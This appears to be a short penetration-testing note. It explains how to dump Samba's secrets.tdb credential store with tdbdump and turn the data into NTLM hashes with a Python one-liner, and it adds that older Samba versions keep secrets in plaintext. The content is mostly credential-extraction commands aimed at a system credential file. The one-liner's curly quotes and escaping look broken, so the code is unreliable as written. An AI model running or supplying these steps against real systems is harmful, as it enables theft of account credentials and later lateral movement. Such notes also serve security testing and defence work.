You can dump the secrets stored in samba file using `tdbdump`
Usage: `tdbdump /var/lib/samba/private/secrets.tdb`

Next you will need to dump the UTF8 encoded `data` field into the following one liner:
``` bash
echo "<secrets.tdb_data_dump>" | python -c “import hashlib,binascii;print binascii.hexlify(hashlib.new(‘md4’,binascii.unhexlify(raw_input().replace(‘\\\’, ‘’).replace(‘00’,’’)).decode(‘utf-8’).encode(‘utf-16le’)).digest())”
```
The above should give you the NTLM hashes stored in Samba.
In older versions of Samba the user's secrets will just be stored in plaintext